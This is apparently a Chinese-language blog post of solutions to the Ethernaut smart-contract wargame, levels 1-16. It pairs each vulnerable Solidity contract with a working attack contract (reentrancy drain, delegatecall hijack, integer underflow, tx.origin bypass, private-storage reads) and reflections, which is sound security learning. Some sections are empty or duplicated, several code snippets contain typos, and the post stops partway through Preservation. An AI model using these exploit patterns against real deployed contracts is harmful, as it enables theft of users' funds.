---
layout:     post
title:      Ethernaut靶场
subtitle:   解题以及心得
date:       2023-11-07
author:     PZQ
header-img: img/post-bg-debug.png
catalog: true
tags:
    - Ethernaut靶场
    - 心得体会
---

# 1.Fallback

### 下面是代码部分

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Fallback {

  mapping(address => uint) public contributions;
  address public owner;

  constructor() {
    owner = msg.sender;
    contributions[msg.sender] = 1000 * (1 ether);
  }

  modifier onlyOwner {
        require(
            msg.sender == owner,
            "caller is not the owner"
        );
        _;
    }

  function contribute() public payable {
    require(msg.value < 0.001 ether);
    contributions[msg.sender] += msg.value;
    if(contributions[msg.sender] > contributions[owner]) {
      owner = msg.sender;
    }
  }
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Fallback {

  mapping(address => uint) public contributions;
  address public owner;

  constructor() {
    owner = msg.sender;
    contributions[msg.sender] = 1000 * (1 ether);
  }

  modifier onlyOwner {
        require(
            msg.sender == owner,
            "caller is not the owner"
        );
        _;
    }

  function contribute() public payable {
    require(msg.value < 0.001 ether);
    contributions[msg.sender] += msg.value;
    if(contributions[msg.sender] > contributions[owner]) {
      owner = msg.sender;
    }
  }
function getContribution() public view returns (uint) {
    return contributions[msg.sender];
  }

  function withdraw() public onlyOwner {
    payable(owner).transfer(address(this).balance);
  }

  receive() external payable {
    require(msg.value > 0 && contributions[msg.sender] > 0);
    owner = msg.sender;
  }
}

```

 这道题的目标是获取合约的所有权，然后将余额减少到0
 这道题的关键就在于这句代码

```solidity
receive() external payable {
    require(msg.value > 0 && contributions[msg.sender] > 0);
    owner = msg.sender;
  }
```

去判断当前调用者的贡献是否大于0，如果大于0，则执行owner = msg.sender,这样就可以去修改合约的拥有者了

### 解题步骤

1.调用contribute函数  
2.利用Transact调用receive修改owner  
3.调用withdraw进行取款  

### 心得体会

1.这道题还是蛮简单的，但是我觉得做题步骤和方法需要去有自己的一套方法

---

# 2.Fallout

**代码部分**

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.6.0;

import 'openzeppelin-contracts-06/math/SafeMath.sol';

contract Fallout {

  using SafeMath for uint256;
  mapping (address => uint) allocations;
  address payable public owner;

  /* constructor */
  function Fal1out() public payable {
    owner = msg.sender;
    allocations[owner] = msg.value;
  }

  modifier onlyOwner {
	        require(
	            msg.sender == owner,
	            "caller is not the owner"
	        );
	        _;
	    }

  function allocate() public payable {
    allocations[msg.sender] = allocations[msg.sender].add(msg.value);
  }
  function sendAllocation(address payable allocator) public {
    require(allocations[allocator] > 0);
    allocator.transfer(allocations[allocator]);
  }

  function collectAllocations() public onlyOwner {
    msg.sender.transfer(address(this).balance);
  }

  function allocatorBalance(address allocator) public view returns (uint) {
    return allocations[allocator];
  }
}
```

## 解题思路和步骤

题目要求：获得合约的所有权
**解题关键**

```solidity
function Fal1out() public payable {
    owner = msg.sender;
    allocations[owner] = msg.value;
  }
```

这个合约的名字为Fallout，这个函数的名字为Fal1out，很像是一个构造函数，所以我们可以通过调用这个函数来实现我们的目标
1.写一个接口，

```solidity
progma solidity ^0.8;
interface Fallout {
    function owner() external view returns(address);
    function Fal1out() external payable;
}
```

### 心得

1.关于0.6版本和0.8版本的构造函数的写法区别
0.8版本

```solidity
contract Foo{
    constructor(){
}
```

0.6版本

```solidity
contract Foo{
    function Foo(){} //构造函数与合约名字相同
}
```

---

# 3.Coin Filp（伪随机数）

**代码部分**

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract CoinFlip {

  uint256 public consecutiveWins;
  uint256 lastHash;
  uint256 FACTOR = 57896044618658097711785492504343953926634992332820282019728792003956564819968;

  constructor() {
    consecutiveWins = 0;
  }

  function flip(bool _guess) public returns (bool) {
    uint256 blockValue = uint256(blockhash(block.number - 1));

    if (lastHash == blockValue) {
      revert();
    }

    lastHash = blockValue;
    uint256 coinFlip = blockValue / FACTOR;
    bool side = coinFlip == 1 ? true : false;

    if (side == _guess) {
      consecutiveWins++;
      return true;
    } else {
      consecutiveWins = 0;
      return false;
    }
  }
}
```

### 解题思路以及步骤

1.目标是连续十次猜出正确结果
2.我们在攻击合约里面创建一个函数flip，去调用目标合约里面的flip,放入我们guess为参数，接下来我们的目标就是获得guess的值
3.如何获得guess的值，于是我们在攻击合约里面创建一个_guess函数用来获取guess的值，然后复制下用于guess生成的代码，然后返回结果
**解题关键**
1.创建一个Hack合约

```solidity
contract Hack{
	CoinFile private immutable target;
        uint256 FACTOR = 57896044618658097711785492504343953926634992332820282019728792003956564819968;
	constructor(address _target) {
		target = CoinFlip(_target);

	}
	function flip() external {
		bool guess = _guess;
		require( target.flie(guess),"guess failed");
	}
	function _guess() private view returns(bool){
		uint256 blockValue = uint256(blockhash(block.number - 1));
		uint256 coinFlip = blockValue / FACTOR;
                bool side = coinFlip == 1 ? true : false;
		return side;

	}
}

```

### 心得

1.关于伪随机数的一些理解：
类似于真正的随机数序列，但实际上是通过确定的算法计算得到的。与真随机数相比较的话，伪随机数是通过确定性的、可重复的算法生成的。合约里面的体现就在于（通过这道题来看），如果是真正的随机数，合约会直接通过random来生成，而不会去用大量的计算来得到的

---

# 4.Telephone

**源代码部分**

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Telephone {

  address public owner;

  constructor() {
    owner = msg.sender;
  }

  function changeOwner(address _owner) public {
    if (tx.origin != msg.sender) {
      owner = _owner;
    }
  }
}
```

**解决代码**

```solidity
contract Hack {
    constructor(address _target) {
        // tx.origin = msg.sender
        // msg.sender = address(this)
        Telephone(_target).changeOwner(msg.sender);
    }
}
```

### 解题思路以及步骤

1.利用其他合约去调用该合约，使得tx.origin=自己的合约地址，msg.sender=合约地址，满足条件，成功修改owner的值
**解题关键**

```solidity
if (tx.origin != msg.sender) {
      owner = _owner;
    }
```

### 心得

关于tx.origin和msg.sender的区别
**tx.origin**是发起交易的用户
**msg.sender**是当前直接调用这个合约的即时账户
用一个例子来举例吧
Alice -> A -> B
Alice调用A合约，然后A合约去调用B合约
在A合约中，tx.origin和msg.sender都是Alice
但是在B合约中，tx.origin是Alice，msg.sender是A合约

---

# 5.Token

**源代码部分**

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.6.0;

contract Token {

  mapping(address => uint) balances;
  uint public totalSupply;

  constructor(uint _initialSupply) public {
    balances[msg.sender] = totalSupply = _initialSupply;
  }

  function transfer(address _to, uint _value) public returns (bool) {
    require(balances[msg.sender] - _value >= 0);
    balances[msg.sender] -= _value;
    balances[_to] += _value;
    return true;
  }

  function balanceOf(address _owner) public view returns (uint balance) {
    return balances[_owner];
  }
}
```

**解决代码**

```solidity
pragma solidity ^0.8;

interface IToken {
    function balanceOf(address) external view returns (uint256);
    function transfer(address to, uint256 value) external returns (bool);
}

contract Hack {
    constructor(address _target) {
        IToken(_target).transfer(msg.sender, 1);
    }
}
```

### 解题思路以及步骤

1.我们可以看到当前版本是0.6的，当时还没有内置safemath，所以我们可以通过上溢或者下溢的方法来达到我们的目的
2.在解题关键里面的第二段代码我们可以看到，如果我们使用一个空账号传入参数为1，这样就会满足balances[msg.sender] - _value >= 0的条件，从而达到我们的目的
**解题关键**

```solidity
pragma solidity ^0.6.0;

require(balances[msg.sender] - _value >= 0);
```

### 心得

关于数字溢出这个安全漏洞，其实原理是很简单的，但是找到关于他的漏洞需要一定的经验要求和观察要求。

---

# 6.Delegation

**源代码部分**

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Delegate {

  address public owner;

  constructor(address _owner) {
    owner = _owner;
  }

  function pwn() public {
    owner = msg.sender;
  }
}

contract Delegation {

  address public owner;
  Delegate delegate;

  constructor(address _delegateAddress) {
    delegate = Delegate(_delegateAddress);
    owner = msg.sender;
  }

  fallback() external {
    (bool result,) = address(delegate).delegatecall(msg.data);
    if (result) {
      this;
    }
  }
}
```

**解决代码**

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Delegate {

  address public owner;

  constructor(address _owner) {
    owner = _owner;
  }

  function pwn() public {
    owner = msg.sender;
  }
}

contract Delegation {

  address public owner;
  Delegate delegate;

  constructor(address _delegateAddress) {
    delegate = Delegate(_delegateAddress);
    owner = msg.sender;
  }

  fallback() external {
    (bool result,) = address(delegate).delegatecall(msg.data);
    if (result) {
      this;
    }
  }
}
```

### 解题思路以及步骤

1.获得部署合约地址，然后传入地址部署合约Delegate，然后调用pwn函数，改变owner
2.原因就是出在delegatecall的使用上面，Delegation合约delegatecall Delegate合约，使得该合约的状态发生变化（具体原因看心得部分）
**解题关键**

```solidity
 (bool result,) = address(delegate).delegatecall(msg.data);
```

### 心得

**关于call和delegatecall的区别和简单介绍：**
介绍这一部分的话我就全部选取wtf里面的

---

# 7.Force

**源代码部分**

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Force {/*

                   MEOW ?
         /\_/\   /
    ____/ o o \
  /~____  =ø= /
 (______)__m_m)

*/}

```

**解决代码**

```solidity
pragma solidity ^0.8;

contract Hack {
    constructor(address payable _target) payable {
        selfdestruct(_target);
    }
}
```

### 解题思路以及步骤

1.目标是使合约的余额大于1
2.利用selfdestruct，直接强制向该合约转账，然后满足我们的条件
**解题关键**

```solidity
没有receive或者Follback函数来接受币
```

### 心得

1.关于selfdestruct的理解，selfdestruct是一个比较特别的函数，因为他有强制执行的功能，这个功能是很重要的，我觉得很多攻击合约如果加上selfdestruct一起使用的话肯定能更加强大

---

# 8.Vault

**源代码部分**

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Vault {
  bool public locked;
  bytes32 private password;

  constructor(bytes32 _password) {
    locked = true;
    password = _password;
  }

  function unlock(bytes32 _password) public {
    if (password == _password) {
      locked = false;
    }
  }
}
```

**解决代码**

```solidity
```

### 解题思路以及步骤

1.目标要求我们去开锁，也就是locked = true
2.我们可以看到当我们password = 我们输入的值之后我们才能，解开锁，但是password在一开始的构造函数就已经被赋值成功，所以我们需要去想办法获得password的值才行
3.所以我们需要去借助Web3.0库来帮我们去获得取值
4.打开控制台，输入await web3.eth.getStorageAt(contract.address,1)
5.获取到密码后，传入密码解开锁
**解题关键**

```solidity
bytes32 private password;

if (password == _password) {
      locked = false;
    }
```

### 心得

1.真是受益匪浅了，当时写的时候没有一点思路的，看到web3能获得里面用private标签的变量的值，真是有一点惊讶了。这一点也警示着我以后写合约的时候，千万不能把一些重要的取值放入到类似这种变量里面了

---

# 9.King

**源代码部分**

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract King {

  address king;
  uint public prize;
  address public owner;

  constructor() payable {
    owner = msg.sender;  
    king = msg.sender;
    prize = msg.value;
  }

  receive() external payable {
    require(msg.value >= prize || msg.sender == owner);
    payable(king).transfer(msg.value);
    king = msg.sender;
    prize = msg.value;
  }

  function _king() public view returns (address) {
    return king;
  }
}
```

**解决代码**

```solidity
pragma solidity ^0.8;

interface IKing {
    function prize() external view returns (uint256);
    function _king() external view returns (address);
}

contract Hack {
    constructor(address payable _target) payable {
        uint256 prize = IKing(_target).prize();
        // call King.receive()
        // use call and forward all gas
        (bool ok,) = _target.call{value: prize}("");
        require(ok, "tx failed");
    }

    // receive() external payable {
    //     require(false, "always fail");
    // }
}
```

### 解题思路以及步骤

1.在这个题目中，我们需要成为King,但是这个题目会根据谁提供的币越多谁就会成为新的King，所以我的思路有两个（只看要求出现的思路）

第一就是老老实实的按照规矩来，利用溢出的思想，让我自己在合约里面存入的币就是当前uint256的最大值，这样谁也超不过我

第二就是，不按照规则来，想办法让别人无法传入存入币，这样我也可以一直成为King
最后，发现第二种方法才是可行的

2.这道题的关键在于，当想当前King转币成功后才会更换新的King，所以如果转币一直不能成功的话就不能更换King了

3.所以我们的Hack合约是没有任何fallback或者receive函数，这样当其他人通过第一步require后，向hack合约转账就会失败，从而无法改变当时King。
**解题关键**

```solidity
require(msg.value >= prize || msg.sender == owner);
    payable(king).transfer(msg.value);
    king = msg.sender;
    prize = msg.value;
```

### 心得

1.这道题的细节其实还是比较难发现的，因为一般人在思考这道题的时候，会很难相信到第二种方法，我也是看了教程的接受后我才想到的，只能说自己写的题还是太少了，哈哈

---

# 10.Re-entrancy

**源代码部分**

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.6.12;

import 'openzeppelin-contracts-06/math/SafeMath.sol';

contract Reentrance {

  using SafeMath for uint256;
  mapping(address => uint) public balances;

  function donate(address _to) public payable {
    balances[_to] = balances[_to].add(msg.value);
  }

  function balanceOf(address _who) public view returns (uint balance) {
    return balances[_who];
  }

  function withdraw(uint _amount) public {
    if(balances[msg.sender] >= _amount) {
      (bool result,) = msg.sender.call{value:_amount}("");
      if(result) {
        _amount;
      }
      balances[msg.sender] -= _amount;
    }
  }

  receive() external payable {}
}

```

**解决代码**

```solidity
pragma solidity ^0.8;

interface IReentrancy {
    function donate(address) external payable;
    function withdraw(uint256) external;
}

contract Hack {
    IReentrancy private immutable target;

    constructor(address _target) {
        target = IReentrancy(_target);
    }

    // NOTE: attack cannot be called inside constructor
    function attack() external payable {
        target.donate{value: 1e18}(address(this));
        target.withdraw(1e18);

        require(address(target).balance == 0, "target balance > 0");
        selfdestruct(payable(msg.sender));
    }

    receive() external payable {
        uint256 amount = min(1e18, address(target).balance);
        if (amount > 0) {
            target.withdraw(amount);
        }
    }

    function min(uint256 x, uint256 y) private pure returns (uint256) {
        return x <= y ? x : y;
    }
}
```

### 解题思路以及步骤

**解题关键**
1.这道题需要我们把所以的资金全部转走。看到withdraw函数里面合约是先转走钱，然后在改变状态，这样很容易发现这个就是一个很典型的重入攻击
2.所以，我们定义了两个函数第一个是attack，他先传入了一个eth，这样才可以进行转账，接着就是调用withdraw函数进行转账，其中这个函数里面添加了一个require，这样是为了防止被攻击者合约为0时，我们依然进行转账，这样我们是拿不到的，最后是一个销毁合约，如果提取完之后自动进行销毁，然后把币转到我们的账户中
3.我们还加入receive，在里面继续去调用withdraw函数
4.这样通过这两个函数，我们想调用attack想合约里面转入币，然后进行提取，在被攻击合约中先进行验证，验证成功后，开始转账，这样就会触发receive函数，继续调用取款函数，这样周而复始，直到被攻击合约余额为0时，攻击结束，我们攻击成功

```solidity
function withdraw(uint _amount) public {
    if(balances[msg.sender] >= _amount) {
      (bool result,) = msg.sender.call{value:_amount}("");
      if(result) {
        _amount;
      }
      balances[msg.sender] -= _amount;
    }
  }
```

### 心得

关于一些找到的重入攻击的特点的总结吧

**状态未及时验证：** 典型的重入攻击特点之一是在执行状态修改之前，没有适当地验证状态。这使得攻击者可以在同一调用栈中多次触发函数调用，导致未预期的状态修改。

**函数调用和状态修改分离：** 重入攻击通常涉及到在函数调用中执行状态修改，而攻击者可以在同一调用中通过调用其他函数来实现状态修改，从而绕过正常的状态验证。

**缺乏锁或互斥机制：** 缺乏适当的锁或互斥机制是重入攻击的一个特点。在没有并发保护的情况下，攻击者可以在同一时间内多次调用关键函数，导致重入攻击。

**资金转移中的风险：** 如果智能合约涉及到资金转移，特别是使用send()或transfer()函数，攻击者可能会通过多次调用来多次执行资金转移，导致资金损失。

**对外部调用依赖不当：** 如果合约在外部调用返回之前执行了敏感操作，而没有在执行敏感操作前验证状态，就可能容易受到重入攻击。

**未预期的递归调用:** 重入攻击的原理中涉及到未预期的递归调用，攻击者通过在函数调用链中插入自己的调用，导致函数重复执行。

---

# 11.Elevator

**源代码部分**

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface Building {
  function isLastFloor(uint) external returns (bool);
}

contract Elevator {
  bool public top;
  uint public floor;

  function goTo(uint _floor) public {
    Building building = Building(msg.sender);

    if (! building.isLastFloor(_floor)) {
      floor = _floor;
      top = building.isLastFloor(floor);
    }
  }
}

```

**解决代码**

```solidity
pragma solidity ^0.8;

interface IElevator {
    function goTo(uint256) external;
    function top() external view returns (bool);
}

contract Hack {
    IElevator private immutable target;
    uint256 count;

    constructor(address _target) {
        target = IElevator(_target);
    }

    function pwn() external {
        target.goTo(1);
        require(target.top(), "not top");
    }

    function isLastFloor(uint256) external returns (bool) {
        count++;
        return count > 1;
    }
}
```

### 解题思路以及步骤

1.这道题的目标是达到目标的顶点
2.从解题关键代码里我们可以看出，这段代码会对isLastFloor(_floor)进行两次判断，第一线返回false，第二次则需要返回true，所以我们在设置攻击合约的时候就需要对其进行设置，使的第一次返回false，第二次返回true
3.在攻击合约中，我们使用count来记录调用的次数，第一次调用返回false，第二次返回true，实现我们的目标
**解题关键**

```solidity
if (! building.isLastFloor(_floor)) {
      floor = _floor;
      top = building.isLastFloor(floor);
    }
```

### 心得

这道题我学到最大的两个点，一个是关于**解题关键**这个思想，先返回false后返回true这个流程，让我有点觉得设计的很巧妙
另一个就是关于对被攻击合约的重写问题，在攻击合约中重新了被攻击合约里面Building 接口中的 isLastFloor 函数。这一点我还没有在写题中自己写过，刚好可以去学习一下

---

# 12.Privacy

**源代码部分**

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Privacy {

  bool public locked = true;
  uint256 public ID = block.timestamp;
  uint8 private flattening = 10;
  uint8 private denomination = 255;
  uint16 private awkwardness = uint16(block.timestamp);
  bytes32[3] private data;

  constructor(bytes32[3] memory _data) {
    data = _data;
  }

  function unlock(bytes16 _key) public {
    require(_key == bytes16(data[2]));
    locked = false;
  }

  /*
    A bunch of super advanced solidity algorithms...

      ,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`
      .,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,
      *.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^         ,---/V\
      `*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.    ~|__(o.o)
      ^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'^`*.,*'  UU  UU
  */
}

```

**解决代码**

```solidity
pragma solidity ^0.8;

contract Privacy {
    // 0
    bool public locked = true;
    // 1
    uint256 public ID = block.timestamp;
    // 2
    uint8 private flattening = 10;
    // 2
    uint8 private denomination = 255;
    // 2
    uint16 private awkwardness = uint16(block.timestamp);
    // 3, 4, 5
    bytes32[3] private data;

    constructor(bytes32[3] memory _data) {
        data = _data;
    }

    function unlock(bytes16 _key) public {
        require(_key == bytes16(data[2]));
        locked = false;
    }
}

/*
addr = "0xF0Bea74fD87326a553a49E19dd3C9eF876Ac2bde"
data = await web3.eth.getStorageAt(addr, 5)
key = data.slice(0, 34)*/

interface IPrivacy {
    function locked() external view returns (bool);
    function unlock(bytes16 _key) external;
}
```

### 解题思路以及步骤

1.解锁这个合约，需要满足**require(_key == bytes16(data[2]))** 也就是说我们需要去找到data 数组的第三个元素转换为 bytes16 类型的值
2.如何去获取到这个值，其实这个与我们前面写到的**Vault** 考点一样，我们依然可以通过web3.0来获取他的值
3.但是这道题的关键是在于我们需要了解到智能合约中状态变量是如何储存的，才能获取到他的值
4.打开控制台输入addr = "0xF0Bea74fD87326a553a49E19dd3C9eF876Ac2bde"
data = await web3.eth.getStorageAt(addr, 5) **查询存储在第五个位置的数据**  
key = data.slice(0, 2 + 2*16）**转化为bytes16**

**解题关键**

```solidity
function unlock(bytes16 _key) public {
        require(_key == bytes16(data[2]));
        locked = false;
    }
```

### 心得

**智能合约中状态变量是如何储存的**
拿我们这道题举例子
第一个变量是bool类型，所以他将被储存在地0个位置上面
每个位置最多容纳32个字节
第二个变量是uint256,他是32个字节，所以他被储存在地一个位置上面  
接下来的uint8,uint8,uint16 他们都储存在第二个位置上面
对于固定大小的数组，这些数组将会使用下一个位置，也就是三个位置开始，但是因为他们每个都是32个字节所以，这个数值总共需要三个位置来储存，也就是3，4，5

**key = data.slice(0, 2 + 2*16) 的解释**

key = data.slice(0, 2 + 2*16)：对获取的数据进行切片操作，从 data 的开头（索引 0）开始切取 2 + 2*16 个字符。这个长度计算的部分是 2 个字符（即 4 个十六进制数字）加上 2*16 个字符（即 32 个十六进制数字），总共是 36 个字符。这是因为每个字节（8 位）用两个十六进制数字表示，而 bytes16 有 16 个字节。

解释 key 的结果： 这一步的目的是将获取的数据切片并转化为 bytes16 类型。在以太坊合约中，有时候需要以固定长度的 bytes 或 bytes32 来表示数据。这里的 key 变量可能是合约中的一个标识符或者密钥，用于后续的操作

---

# 13.Gatekeeper One

**源代码部分**

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract GatekeeperOne {

  address public entrant;

  modifier gateOne() {
    require(msg.sender != tx.origin);
    _;
  }

  modifier gateTwo() {
    require(gasleft() % 8191 == 0);
    _;
  }

  modifier gateThree(bytes8 _gateKey) {
      require(uint32(uint64(_gateKey)) == uint16(uint64(_gateKey)), "GatekeeperOne: invalid gateThree part one");
      require(uint32(uint64(_gateKey)) != uint64(_gateKey), "GatekeeperOne: invalid gateThree part two");
      require(uint32(uint64(_gateKey)) == uint16(uint160(tx.origin)), "GatekeeperOne: invalid gateThree part three");
    _;
  }

  function enter(bytes8 _gateKey) public gateOne gateTwo gateThree(_gateKey) returns (bool) {
    entrant = tx.origin;
    return true;
  }
}

```

**解决代码**

```solidity
pragma solidity ^0.8;

interface IGateKeeperOne {
    function entrant() external view returns (address);
    function enter(bytes8) external returns (bool);
}

contract Hack {
    function enter(address _target, uint256 gas) external {
        IGateKeeperOne target = IGateKeeperOne(_target);
        // k = uint64(key)
        // 1. uint32(k) = uint16(k)
        // 2. uint32(k) != k
        // 3. uint32(k) == uint16(uint160(tx.origin))

        // 3. uint32(k) == uint16(uint160(tx.origin))
        // 1. uint32(k) = uint16(k)
        uint16 k16 = uint16(uint160(tx.origin));
        // 2. uint32(k) != k
        uint64 k64 = uint64(1 << 63) + uint64(k16);

        bytes8 key = bytes8(k64);

        require(gas < 8191, "gas > 8191");
        require(target.enter{gas: 8191 * 10 + gas}(key), "failed");
    }
}

contract GatekeeperOne {
    address public entrant;

    modifier gateOne() {
        require(msg.sender != tx.origin);
        _;
    }

    modifier gateTwo() {
        require(gasleft() % 8191 == 0);
        _;
    }

    modifier gateThree(bytes8 _gateKey) {
        require(uint32(uint64(_gateKey)) == uint16(uint64(_gateKey)), "GatekeeperOne: invalid gateThree part one");
        require(uint32(uint64(_gateKey)) != uint64(_gateKey), "GatekeeperOne: invalid gateThree part two");
        require(uint32(uint64(_gateKey)) == uint16(uint160(tx.origin)), "GatekeeperOne: invalid gateThree part three");
        _;
    }

    function enter(bytes8 _gateKey) public gateOne gateTwo gateThree(_gateKey) returns (bool) {
        entrant = tx.origin;
        return true;
    }
}
```

### 解题思路以及步骤

**解题关键**

```solidity

```

### 心得

---

# 14.Gatekeeper Two

**源代码部分**

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract GatekeeperTwo {

  address public entrant;

  modifier gateOne() {
    require(msg.sender != tx.origin);
    _;
  }

  modifier gateTwo() {
    uint x;
    assembly { x := extcodesize(caller()) }
    require(x == 0);
    _;
  }

  modifier gateThree(bytes8 _gateKey) {
    require(uint64(bytes8(keccak256(abi.encodePacked(msg.sender)))) ^ uint64(_gateKey) == type(uint64).max);
    _;
  }

  function enter(bytes8 _gateKey) public gateOne gateTwo gateThree(_gateKey) returns (bool) {
    entrant = tx.origin;
    return true;
  }
}

```

**解决代码**

```solidity
pragma solidity ^0.8;

interface IGateKeeperTwo {
    function entrant() external view returns (address);
    function enter(bytes8) external returns (bool);
}

contract Hack {
    constructor(IGateKeeperTwo target) {
        // Bitwise xor
        // a     = 1010
        // b     = 0110
        // a ^ b = 1100

        // a ^ a ^ b = b

        // a     = 1010
        // a     = 1010
        // a ^ a = 0000

        // max = 11...11
        // s ^ key = max
        // s ^ s ^ key = s ^ max 
        //         key = s ^ max 
        uint64 s = uint64(bytes8(keccak256(abi.encodePacked(address(this)))));
        uint64 k = type(uint64).max ^ s;
        bytes8 key = bytes8(k);
        require(target.enter(key), "failed");
    }
}
```

### 解题思路以及步骤

1.这道题要求我们注册成为通行证，然后完成任务
2.在解题关键里面有三个要求 
**gateOne**:解决这个很简单，我们只需要写一个合约去调用这个这个函数就可以满足要求
**gateTwo**:第二个 修饰器的目的是在修饰的函数执行前检查调用者是否为外部账户而不是合约。如果调用者是合约（extcodesize 不为 0），则会触发 require 异常，阻止函数的执行，所以我们在攻击合约的构造函数里面进行调用就可以满足条件了
**gateThree**:看起来复杂的很多，我们把他分为两块

```solidity
uint64 s = uint64(bytes8(keccak256(abi.encodePacked(msg.sender))));

 ^uint64(Key) == type(uint64).max);

关于异或运算的法制

  a   = 1010
  b   = 0110
  a ^ b = 1100
 所以我们得到一个公式如下
  a ^ a ^ b = b
 公式的验证
  a     = 1010
  a     = 1010
  a ^ a = 0000
  得到我们的答案
  max = 11...11
  s ^ key = max
  s ^ s ^ key = s ^ max 
  key = s ^ max 

得到我们的答案 
uint64 = s ^ type(uint64).max);
```

**解题关键**

```solidity
modifier gateOne() {
    require(msg.sender != tx.origin);
    _;
  }

  modifier gateTwo() {
    uint x;
    assembly { x := extcodesize(caller()) }
    require(x == 0);
    _;
  }

  modifier gateThree(bytes8 _gateKey) {
    require(uint64(bytes8(keccak256(abi.encodePacked(msg.sender)))) ^ uint64(_gateKey) == type(uint64).max);
    _;
  }
```

### 心得

1.关于

```solidity
 assembly { x := extcodesize(caller()) }
    require(x == 0);
    _;
```

如何去解决问题，了解到通过构造函数就可以满足条件

2.关于异或运算的法制的一个回顾吧

---

# 15.Naught Coin

**源代码部分**

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import 'openzeppelin-contracts-08/token/ERC20/ERC20.sol';

 contract NaughtCoin is ERC20 {

  // string public constant name = 'NaughtCoin';
  // string public constant symbol = '0x0';
  // uint public constant decimals = 18;
  uint public timeLock = block.timestamp + 10 * 365 days;
  uint256 public INITIAL_SUPPLY;
  address public player;

  constructor(address _player) 
  ERC20('NaughtCoin', '0x0') {
    player = _player;
    INITIAL_SUPPLY = 1000000 * (10**uint256(decimals()));
    // _totalSupply = INITIAL_SUPPLY;
    // _balances[player] = INITIAL_SUPPLY;
    _mint(player, INITIAL_SUPPLY);
    emit Transfer(address(0), player, INITIAL_SUPPLY);
  }

  function transfer(address _to, uint256 _value) override public lockTokens returns(bool) {
    super.transfer(_to, _value);
  }

  // Prevent the initial owner from transferring tokens until the timelock has passed
  modifier lockTokens() {
    if (msg.sender == player) {
      require(block.timestamp > timeLock);
      _;
    } else {
     _;
    }
  } 
} 
```

**解决代码**

```solidity
pragma solidity ^0.8;

interface INaughtCoin {
    function player() external view returns (address);
}

interface IERC20 {
    function balanceOf(address account) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function transferFrom(address sender, address recipient, uint256 amount) external returns (bool);
}

// 1. Deploy
// 2. coin.approve(hack, amount)
// 3. pwn
contract Hack {
    function pwn(IERC20 coin) external {
        address player = INaughtCoin(address(coin)).player();
        uint256 bal = coin.balanceOf(player);
        coin.transferFrom(player, address(this), bal);
    }
}
```

### 解题思路以及步骤

1.这道题需要我们转出全部余额，但是在transfer我们可以看到，我们需要等十年我们才能提取货币
2.所以我们可以借助ERC20的transferFrom接口来实现我们的转账功能，因为transferFrom没有要求需要10年才能提取的要求
3.所以我们需要三个接口，第一个是查询代币的余额，第二个则是需要我们授权给其他账户使他能够取出余额，最好就是调用pwn函数进行取款
4.我们先部署Hack合约，然后查出NaughtCoin地址，然后选择ERC20接口加载他，然后去授权，最后回到Hack合约进行余额的提取

**解题关键**

```solidity
function transfer(address _to, uint256 _value) override public lockTokens returns(bool) {
    super.transfer(_to, _value);
  }
```

### 心得

1.最大的心得就是使用ERC20接口的代币还可以通过transferFrom来进行提取，写这道题让我对代币的转出的流程有了一点认知

---

# 16.Preservation

**源代码部分**

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Preservation {

  // public library contracts 
  address public timeZone1Library;
  address public timeZone2Library;
  address public owner; 
  uint storedTime;
  // Sets the function signature for delegatecall
  bytes4 constant setTimeSignature = bytes4(keccak256("setTime(uint256)"));

  constructor(address _timeZone1LibraryAddress, address _timeZone2LibraryAddress) {
    timeZone1Library = _timeZone1LibraryAddress; 
    timeZone2Library = _timeZone2LibraryAddress; 
    owner = msg.sender;
  }

  // set the time for timezone 1
  function setFirstTime(uint _timeStamp) public {
    timeZone1Library.delegatecall(abi.encodePacked(setTimeSignature, _timeStamp));
  }

  // set the time for timezone 2
  function setSecondTime(uint _timeStamp) public {
    timeZone2Library.delegatecall(abi.encodePacked(setTimeSignature, _timeStamp));
  }
}

// Simple library contract to set the time
contract LibraryContract {

  // stores a timestamp 
  uint storedTime;  

  function setTime(uint _time) public {
    storedTime = _time;
  }
}

```

**解决代码**

```solidity
pragma solidity ^0.8;

interface IPreservation {
    function owner() external view returns (address);
    function setFirstTime(uint256) external;
}

contract Hack {
    // Align storage layout same as Preservation
    address public timeZone1Library;
    address public timeZone2Library;
    address public owner;

    function attack(IPreservation target) external {
        // set library to this contract
        target.setFirstTime(uint256(uint160(address(this))));
        // call setFirstTime to execute code inside this contract and update owner state variable
        // To pass this challenge, new owner must be the player (msg.sender)
        target.setFirstTime(uint256(uint160(msg.sender)));
        require(target.owner() == msg.sender, "hack failed");
    }

    function setTime(uint256 _owner) public {
        owner = address(uint160(_owner));
    }
}
```

### 解题思路以及步骤

1.这道题的题目要求是获得这个合约的所有权
2.我们可以看到这个合约是没有任何可以改变所以权的函数
